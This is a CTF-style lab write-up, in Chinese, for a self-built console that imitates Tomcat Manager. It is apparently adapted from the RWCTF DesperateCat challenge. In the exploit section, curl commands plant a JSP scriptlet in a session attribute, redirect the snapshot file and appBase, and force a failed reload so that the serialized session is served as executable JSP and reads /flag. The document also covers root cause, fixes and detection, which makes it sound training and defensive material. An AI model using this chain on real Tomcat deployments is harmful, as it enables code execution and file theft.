# WriteUp · 22 Anvil Ops 会话与刷新（Tomcat 会话持久化形态）

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Anvil Ops 运维中台 · 会话与刷新控制台（自建；按 Tomcat Manager 9.0.120 页面形态实现，见 §9） |
| 栈 | Java 17 + Servlet 3.1 + Tomcat 9（`tomcat:9.0-jdk17-temurin`），会话持久化与刷新由容器 `StandardManager`/`StandardContext` 完成 |
| 容器端口 | 宿主 `127.0.0.1:18222` → 容器 `8080` |
| 镜像名 | `upload-labs-next/anvil-22:1` |
| flag 环境变量 | `PALA_FLAG` / `LAB_FLAG`，入口脚本写入 `/flag`，权限 444 |
| 演示账号 | `appdev` / `Anvil@2026`（许澄） |
| 运行时目录 | 应用根 `$CATALINA_HOME/webapps/ROOT`，快照目录 `/var/anvil/snapshots`，种子 `/opt/anvil/seed` |
| 验收断言 | `checks/solve.sh` 六段 + 清理段（结果见 `docs/progress-anvil.md`） |

## 2. 环境与启动

```bash
docker compose -f systems/anvil-ops/levels/22-session-refresh/docker/docker-compose.yaml build
LAB_PORT=18222 docker compose -f systems/anvil-ops/levels/22-session-refresh/docker/docker-compose.yaml up -d
LAB_PORT=18222 bash systems/anvil-ops/levels/22-session-refresh/checks/solve.sh
docker compose -f systems/anvil-ops/levels/22-session-refresh/docker/docker-compose.yaml down -v
```

构建阶段编译共享外壳 `shell/java` 与 `src/src/appx`，把 `src/web` 覆盖到 `webapps/ROOT`，复制 `shell/assets/manager.css`；Host 的 `backgroundProcessorDelay` 调到 1 秒，让「自动刷新」对 `WEB-INF/lib` 的变化在 1 秒左右作出反应；入口脚本每次启动清掉上一轮留下的快照文件与 `ext-*.jar`。

## 3. 业务链路

1. `/manager/html/login` 登录 → `/manager/html`：应用表（路径、版本、运行状态、会话数、命令）、会话表（编号、用户、创建、最近访问、属性数）、刷新策略速览、会话扩展上传、平台信息。
2. 会话详情页显示编号、创建/最近访问、属性清单；诊断备注以属性 `diag` 存进会话，页面上按 HTML 转义显示。
3. 「刷新」按钮调用容器 `context.reload()`：停止应用 → 恢复 → 启动。快照文件名不为空时，会话在停止阶段写入快照文件，在启动阶段读回，用户不会掉线。
4. 「刷新策略」可以改快照文件名、自动刷新开关、应用目录。三项设置分别只做自己那一层的校验（见 §4）。
5. 「会话扩展」上传 jar 到 `WEB-INF/lib`，自动刷新打开时容器重新加载应用。

## 4. 相关源码

| 文件 | 行 | 说明 |
|---|---|---|
| `src/src/appx/PolicyServlet.java` | 73 | 快照文件名只校验「绝对路径且在 `/var/anvil/snapshots` 之内、不含 `..`」 |
| `src/src/appx/PolicyServlet.java` | 82 | 应用目录只校验「绝对路径且是已存在目录」 |
| `src/src/appx/PolicyServlet.java` | 88–92 | 三项设置直接写到运行中的 `StandardManager`/`StandardContext`/`Host` |
| `src/src/appx/ExtServlet.java` | 34 | 扩展包只校验文件后缀是 `.jar`，不校验内容是不是 ZIP |
| `src/src/appx/ExtServlet.java` | 39–44 | 写入 `WEB-INF/lib/ext-<时间戳>.jar` |
| `src/src/appx/Ctx.java` | 15–25 | 从 `ServletContext` 反射取 `StandardContext`（容器内部结构） |
| `src/src/appx/ReloadServlet.java` | 24–32 | 请求返回后在后台线程执行一次 `context.reload()` |
| `docker/docker-entrypoint.sh` | 9–19 | 写 `/flag`、建快照目录、清理上一轮快照与扩展包 |
| `docker/Dockerfile` | 12 | Host 扫描间隔 1 秒 |

## 5. 根因

会话快照是否「可见」，由三个互不相干的东西分别决定，而控制台把它们当成三个独立设置：

1. **快照文件名**（`StandardManager.pathname`）决定会话写到哪个文件。控制台只把文件限制在 `/var/anvil/snapshots` 内，这个目录本身不在任何应用的文档根下。
2. **自动刷新**（`StandardContext.reloadable`）决定 `WEB-INF/classes`、`WEB-INF/lib` 变化时容器是否重新加载应用。
3. **应用目录**（`Host.appBase`）决定容器在哪个目录下寻找要部署的子目录。控制台只校验目录存在，不校验它是谁的上级目录。

把它设成 `/var/anvil` 时，快照目录 `snapshots` 成了子目录，被容器当作独立应用部署到 `/snapshots`——快照文件于是变成「应用目录里的一个 .jsp 文件」。而快照文件的内容是 Java 序列化流，属性值以 modified UTF-8 原样写入：只要属性值里带 `<% ... %>`，这份文件被当 JSP 请求时，序列化头等字节作为模板文本输出，`<% ... %>` 之间被 Jasper 当脚本编译执行。

最后一环是让快照**留在磁盘上**。刷新成功时 `StandardManager` 读回快照后会删除文件；只有刷新**失败**（`WEB-INF/lib` 里存在非法 jar，`ZipException: zip END header not found` 让应用启动失败）时文件才留存，同时该应用整体变成 404——这也是原题解的注意点（见 §9）。

所以完整链条是：会话属性里放页面片段 → 快照文件名指向快照目录 → 自动刷新打开 → 应用目录指向快照目录的上级 → 上传一个后缀合法、内容非 ZIP 的扩展包触发刷新 → 刷新失败、快照留存、快照目录已被部署 → 请求 `/snapshots/session.jsp` 执行页面片段读 `/flag`。

## 6. 复现步骤

### 6.1 正常业务

```bash
curl -sS -o /dev/null -w '%{http_code} %{redirect_url}\n' http://127.0.0.1:18222/manager/html
# 302 http://127.0.0.1:18222/manager/html/login

curl -sS -c cj -b cj -o /dev/null -w '%{http_code}\n' \
  -d 'username=appdev&password=Anvil%402026' http://127.0.0.1:18222/manager/html/login
# 302

curl -sS -c cj -b cj http://127.0.0.1:18222/manager/html | grep -o 'SESSIONS.ser'
# SESSIONS.ser        （默认快照文件名，写在应用的 work 目录）

curl -sS -c cj -b cj -X POST http://127.0.0.1:18222/manager/html/reload -o /dev/null -w '%{http_code}\n'
# 302
curl -sS -c cj -b cj -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18222/manager/html
# 200     （刷新后会话仍在，编号不变）
```

### 6.2 负对照

```bash
# 未登录改策略/看会话
curl -sS -o /dev/null -w '%{http_code}\n' -X POST -d 'pathname=/var/anvil/snapshots/x.jsp' \
  http://127.0.0.1:18222/manager/html/policy                      # 401
curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18222/manager/html/session   # 302

# 快照文件写到快照目录之外
curl -sS -c cj -b cj -o /dev/null -w '%{http_code}\n' --data-urlencode 'pathname=/etc/session.jsp' \
  -d 'reloadable=on' http://127.0.0.1:18222/manager/html/policy    # 400
# 快照目录不存在时：400；扩展包不是 jar 后缀时：403 且不落盘
# 自动刷新关闭 + 上传非法 jar：20 秒后控制台仍 200，快照目录为空
# 快照文件名留空 + 手动刷新：刷新后会话丢失（控制台 302 回登录页），也不写快照文件
# 应用目录仍是 webapps 时：/snapshots/session.jsp -> 404
```

### 6.3 预期利用

```bash
# 1. 诊断备注里放页面片段（页面上会被转义显示，存进会话的是原文）
cat > diag.txt <<'JSP'
<% String f = new String(java.nio.file.Files.readAllBytes(java.nio.file.Paths.get("/flag")), "UTF-8"); out.print("LEAK[" + f.trim() + "]"); %>
JSP
curl -sS -c cj -b cj -o /dev/null -w '%{http_code}\n' --data-urlencode diag@diag.txt \
  http://127.0.0.1:18222/manager/html/session                     # 302

# 2. 快照文件名指向快照目录；自动刷新打开；应用目录指向它的上级
curl -sS -c cj -b cj -o /dev/null -w '%{http_code}\n' \
  --data-urlencode 'pathname=/var/anvil/snapshots/session.jsp' \
  -d 'reloadable=on' --data-urlencode 'appBase=/var/anvil' \
  http://127.0.0.1:18222/manager/html/policy                     # 302

# 3. 上传后缀 .jar、内容不是 ZIP 的扩展包，触发一次失败的刷新
printf 'not a zip archive\n' > probe.jar
curl -sS -c cj -b cj -o /dev/null -w '%{http_code}\n' -F 'extFile=@probe.jar;filename=probe.jar' \
  http://127.0.0.1:18222/manager/html/ext                         # 302

# 4. 等到应用刷新失败（控制台 404），快照文件留在快照目录
curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18222/manager/html        # 404
docker exec <容器> ls -l /var/anvil/snapshots/session.jsp

# 5. 快照目录已被部署成 /snapshots，直接请求快照文件
curl -sS http://127.0.0.1:18222/snapshots/session.jsp | strings | grep -o 'LEAK\[[^]]*\]'
```

实际输出（`/snapshots/session.jsp` 响应里同时有序列化字节与执行结果）：

```
LEAK[<注入的 flag>]
```

## 7. flag 获取与验证

```
<注入的 flag>
```

出现在 `GET /snapshots/session.jsp` 的响应里。`checks/solve.sh` 第 [3] 段与第 [6] 段都用 `grep -a -c` 在响应文件里逐字符比对 `$FLAG`，并与容器内 `cat /flag` 的结果对照。

## 8. 修复建议

1. **应用目录不可由控制台改**：`appBase` 属于容器启动期配置，运行期修改等价于把任意目录变成应用根。要换部署根，走配置文件 + 重启。
2. **快照与 Web 根物理隔离**：快照目录与所有应用的文档根不重叠，管理台不要提供「把某个目录映射成应用」的能力。
3. **扩展包校验按内容**：不是只认 `.jar` 后缀，而是按 ZIP 结构与 `META-INF` 清单校验；非法包直接拒绝，避免用「刷新失败」当副作用。
4. **刷新失败要可观测**：刷新失败时管理台应显示失败原因并保持可访问（例如在同一 Tomcat 里用独立的管理应用），而不是让管理台跟着一起 404。
5. **会话属性不要承载自由文本**：诊断备注这类自由文本应放独立存储，不要随会话序列化到磁盘；确实要落盘时，落盘位置与写入编码都要按数据而非代码对待（例如 JSON + 严格转义）。
6. **最小权限**：应用进程不应对 `/flag` 之类的目标文件可读；容器内按需挂载只读文件。

## 9. 与真实来源的差异声明

- **不是 Tomcat Manager 本身**：控制台是自建应用（`appx.*` servlet），没有安装 Apache 的 `manager`，也没有 Basic 认证与 `manager-gui` 角色；页面形态按实测的 Tomcat Manager 9.0.120 复刻（见 `docs/evidence/tomcat-manager.md`）。
- **机制是实测真实行为**：`StandardManager` 在 reload 时写 `pathname` 并在启动时读回删除、`Host.setAppBase` 运行期生效、序列化会话文件被当 JSP 编译执行，三项都在本机 Tomcat 9.0.120 上实测，记录见 `docs/evidence/anvil-session.md`（含负对照与原始命令输出）。
- **来源是 CTF 题解（W 级）**：机制与三条件取自 RWCTF 4th `DesperateCat` 的题解原文；原题运行在 Tomcat 8 / Windows，本关在 Tomcat 9.0.120 / Linux 上重新实测，不宣称逐字节复现原题，也不涉及反序列化 gadget。
- **自建业务规则**：会话与刷新控制台、诊断备注、扩展包上传、快照目录校验都是为本关设计的业务；真实 Tomcat 没有这些界面。
- **「刷新失败才留存」是本关的前提**：与题解一致，刷新成功时快照文件会被读回后删除；同理，本关利用完成后控制台本身会 404，这是机制的一部分，不是环境故障。

## 10. 检测与防御视角

- 审计：控制台类操作（改 `appBase`、改 `pathname`、打开 `reloadable`、上传 jar 到 `WEB-INF/lib`）应作为高危变更单独记录并告警；四项同时出现在一个会话里，几乎只有攻击链会这样做。
- 日志：`HostConfig` 的 `Deploying web application directory [/var/anvil/snapshots]` 是把快照目录当应用的直接证据；紧随其后的 `ZipException` 与 `Context [/] reload` 失败是第二条证据。
- 防御层次：配置不可运行期改 → 快照与文档根隔离 → 扩展包按内容校验 → 刷新失败可观测 → 应用最小权限。
